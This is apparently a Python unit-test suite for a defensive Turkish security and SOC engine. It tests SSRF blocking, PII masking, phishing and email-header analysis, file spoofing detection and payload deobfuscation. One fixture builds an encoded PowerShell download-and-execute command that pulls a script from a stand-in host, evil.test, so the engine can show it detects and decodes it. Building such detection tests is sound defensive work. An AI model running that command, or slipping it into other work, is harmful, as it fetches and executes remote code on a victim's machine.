"""SiberKalkan v4 Otomatik Güvenlik ve SOC Birim Test Paketi.

Çalıştırma:
    python -m unittest test_engine.py -v
"""

from __future__ import annotations

import base64
import io
import unittest

from PIL import Image

import security_engine as se


class TestSsrfProtection(unittest.TestCase):
    def test_blocks_loopback_private_and_cloud_metadata_ips(self) -> None:
        for target in ("127.0.0.1", "169.254.169.254", "10.0.0.1", "192.168.1.5", "::1", "localhost"):
            ok, err = se.validate_public_target(target, resolve_dns=False)
            self.assertFalse(ok, f"{target} engellenmeliydi")
            self.assertIn("SSRF", err)

    def test_allows_public_ip(self) -> None:
        ok, err = se.validate_public_target("1.1.1.1", resolve_dns=False)
        self.assertTrue(ok)
        self.assertEqual(err, "")


class TestAlgorithmicValidators(unittest.TestCase):
    def test_tckn_valid_and_invalid(self) -> None:
        self.assertTrue(se.is_valid_tckn("10000000146"))
        self.assertFalse(se.is_valid_tckn("12345678901"))
        self.assertFalse(se.is_valid_tckn("00000000000"))

    def test_iban_mod97(self) -> None:
        self.assertTrue(se.is_valid_iban("TR33 0006 1005 1978 6457 8413 26"))
        self.assertFalse(se.is_valid_iban("TR00 0000 0000 0000 0000 0000 00"))

    def test_luhn_credit_card(self) -> None:
        self.assertTrue(se.is_valid_luhn("4532 0151 1283 0366"))
        self.assertFalse(se.is_valid_luhn("4532 0151 1283 0367"))

    def test_shannon_entropy(self) -> None:
        self.assertLess(se.shannon_entropy("aaaaaaaaaaaa"), 1.0)
        self.assertGreater(se.shannon_entropy("X9kL2mP8qR4zT7wV3nB6"), 4.0)


class TestDlpMasking(unittest.TestCase):
    def test_masks_verified_pii_without_false_positives(self) -> None:
        sample = (
            "TCKN: 10000000146 | Siparis: 99988877766 | "
            "IBAN: TR33 0006 1005 1978 6457 8413 26 | "
            "Token: ghp_9xK2mP7qR4tV8wZ1aB3cD5eF6gH7jK8lM9nO"
        )
        res = se.mask_sensitive_text(sample)
        self.assertIn("[TCKN_GİZLENDİ]", res["masked_text"])
        self.assertIn("99988877766", res["masked_text"])
        self.assertIn("[IBAN_GİZLENDİ]", res["masked_text"])
        self.assertIn("[API_ANAHTARI_GİZLENDİ]", res["masked_text"])
        self.assertGreaterEqual(res["total_masked"], 3)


class TestPhishingAndEmailAuth(unittest.TestCase):
    def test_detects_turkish_social_engineering_and_typosquatting(self) -> None:
        msg = (
            "ACİL: Hakkınızda icra dosyası açıldı, 24 saat içinde e-devlet üzerinden "
            "ödeme yapın: http://ptt-karg0-dogrulama.com/giris"
        )
        res = se.analyze_message_and_urls(msg, enable_network=False)
        self.assertGreaterEqual(res["score"], 65)
        self.assertEqual(res["status"], "critical")
        self.assertGreaterEqual(len(res["social_signals"]), 2)
        self.assertEqual(res["url_count"], 1)

    def test_clean_official_url_is_low_risk(self) -> None:
        res = se.analyze_message_and_urls("https://www.turkiye.gov.tr", enable_network=False)
        self.assertLess(res["score"], 35)
        self.assertEqual(res["status"], "safe")

    def test_parse_spf_and_dmarc_strict(self) -> None:
        res = se.parse_email_auth_records(
            ['"v=spf1 include:_spf.turkiye.gov.tr -all"'],
            ['"v=DMARC1; p=reject; rua=mailto:dmarc@turkiye.gov.tr"'],
        )
        self.assertTrue(res["spf_present"])
        self.assertTrue(res["spf_strict"])
        self.assertTrue(res["dmarc_present"])
        self.assertEqual(res["dmarc_policy"], "reject")
        self.assertEqual(res["status"], "safe")

    def test_parse_spf_and_dmarc_missing(self) -> None:
        res = se.parse_email_auth_records([], [])
        self.assertFalse(res["spf_present"])
        self.assertFalse(res["dmarc_present"])
        self.assertEqual(res["status"], "critical")


class TestFileSecurityAndSanitization(unittest.TestCase):
    def test_detects_magic_bytes_spoofing(self) -> None:
        res = se.analyze_file_security("sozlesme.pdf", b"MZ\x90\x00fake_executable")
        self.assertGreaterEqual(res["score"], 50)
        categories = [s["category"] for s in res["signals"]]
        self.assertTrue(any("Magic-Bytes" in c for c in categories))

    def test_detects_double_extension_and_eicar(self) -> None:
        payload = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        res = se.analyze_file_security("fatura.pdf.exe", payload)
        self.assertEqual(res["score"], 100)

    def test_strips_exif_metadata_from_jpeg(self) -> None:
        buf = io.BytesIO()
        img = Image.new("RGB", (40, 40), color=(16, 185, 129))
        exif = img.getexif()
        exif[271] = "DemoCameraBrand"
        img.save(buf, format="JPEG", exif=exif)
        raw_jpeg = buf.getvalue()

        before = se.analyze_file_security("foto.jpg", raw_jpeg)
        self.assertIn("Make", before["metadata"])

        sanitized = se.sanitize_file_metadata("foto.jpg", raw_jpeg)
        self.assertIsNotNone(sanitized)
        clean_bytes, _, _ = sanitized  # type: ignore[misc]

        after = se.analyze_file_security("foto_temiz.jpg", clean_bytes)
        self.assertNotIn("Make", after["metadata"])


class TestPasswordSecurityAndKAnonymity(unittest.TestCase):
    def test_hibp_k_anonymity_suffix_parser(self) -> None:
        body = "0018A45C4D1DEF81644B54AB7F969B88D65:1\n1E4C9B93F3F0682250B6CF8331B7EE68FD8:3730471\n"
        self.assertEqual(se.parse_hibp_range_response(body, "1E4C9B93F3F0682250B6CF8331B7EE68FD8"), 3730471)
        self.assertEqual(se.parse_hibp_range_response(body, "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF"), 0)

    def test_weak_password_high_risk(self) -> None:
        res = se.analyze_password_security("123456", check_breach=False)
        self.assertGreaterEqual(res["score"], 65)
        self.assertEqual(res["status"], "critical")
        self.assertEqual(res["k_anonymity_prefix"], "7C4A8")

    def test_strong_password_low_risk(self) -> None:
        res = se.analyze_password_security("K9#mP2$vL8@qR4!zW7xN", check_breach=False)
        self.assertLess(res["score"], 35)
        self.assertEqual(res["status"], "safe")
        self.assertGreater(res["entropy_bits"], 100.0)

    def test_generate_strong_password_csprng(self) -> None:
        pw = se.generate_strong_password(20)
        self.assertEqual(len(pw), 20)
        self.assertTrue(any(c.islower() for c in pw))
        self.assertTrue(any(c.isupper() for c in pw))
        self.assertTrue(any(c.isdigit() for c in pw))
        self.assertTrue(any(not c.isalnum() for c in pw))


class TestSocForensicsAndCyberChef(unittest.TestCase):
    def test_email_header_detects_reply_to_spoofing_and_auth_fail(self) -> None:
        raw = (
            "Received: from relay.evil.ru (185.220.101.44) by mx.target.com; Tue, 30 Dec 2026 11:00:00 +0000\n"
            "Authentication-Results: mx.target.com; spf=fail; dkim=fail; dmarc=fail\n"
            "From: Banka <guvenlik@ziraatbank.com.tr>\n"
            "Reply-To: dolandirici@sahte-odeme.xyz\n"
            "Return-Path: <bounce@evil.ru>\n"
        )
        res = se.analyze_email_headers(raw)
        self.assertGreaterEqual(res["score"], 65)
        self.assertEqual(res["status"], "critical")
        self.assertEqual(res["auth_results"]["spf"], "fail")
        self.assertEqual(res["hop_count"], 1)

    def test_email_header_clean_authenticated_message(self) -> None:
        raw = (
            "Authentication-Results: mx.google.com; spf=pass; dkim=pass; dmarc=pass\n"
            "DKIM-Signature: v=1; a=rsa-sha256; d=turkiye.gov.tr\n"
            "From: bildirim@turkiye.gov.tr\n"
            "Return-Path: <bildirim@turkiye.gov.tr>\n"
        )
        res = se.analyze_email_headers(raw)
        self.assertEqual(res["score"], 0)
        self.assertEqual(res["status"], "safe")

    def test_ioc_extraction_defang_and_pivots(self) -> None:
        log = (
            "Alert: hxxps://evil-c2[.]net/a.bin IP 185.220.101.44 "
            "SHA256 44d88612fea8a8f36de82e1278abb02f44d88612fea8a8f36de82e1278abb02f CVE-2024-3094"
        )
        res = se.extract_and_defang_iocs(log)
        self.assertGreaterEqual(res["total"], 4)
        self.assertEqual(res["counts"]["cves"], 1)
        self.assertEqual(res["counts"]["hashes"], 1)
        self.assertIn("hxxps://evil-c2[.]net/a[.]bin", res["defanged_report"])

    def test_jwt_alg_none_and_expired_detection(self) -> None:
        token = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImV4cCI6MTYwMDAwMDAwMH0."
        res = se.deobfuscate_payload(token, mode="auto")
        self.assertTrue(res["ok"])
        self.assertEqual(res["detected_mode"], "jwt")
        cats = [f["category"] for f in res["findings"]]
        self.assertTrue(any("alg=none" in c for c in cats))
        self.assertTrue(any("Süresi Dolmuş" in c for c in cats))

    def test_powershell_encoded_command_deobfuscation(self) -> None:
        cmd = "IEX (New-Object Net.WebClient).DownloadString('http://evil.test/p.ps1')"
        b64 = base64.b64encode(cmd.encode("utf-16le")).decode("ascii")
        res = se.deobfuscate_payload(f"powershell -nop -w hidden -enc {b64}", mode="auto")
        self.assertTrue(res["ok"])
        self.assertIn("DownloadString", res["decoded_text"])
        self.assertGreaterEqual(len(res["findings"]), 1)
        self.assertIn("http://evil.test/p.ps1", res["extracted_urls"])

    def test_url_and_base64_deobfuscation(self) -> None:
        res_url = se.deobfuscate_payload("https%3A%2F%2Fexample.com%2Flogin", mode="auto")
        self.assertTrue(res_url["ok"])
        self.assertEqual(res_url["decoded_text"], "https://example.com/login")
        res_b64 = se.deobfuscate_payload(base64.b64encode(b"gizli-mesaj").decode("ascii"), mode="base64")
        self.assertTrue(res_b64["ok"])
        self.assertEqual(res_b64["decoded_text"], "gizli-mesaj")


if __name__ == "__main__":
    unittest.main()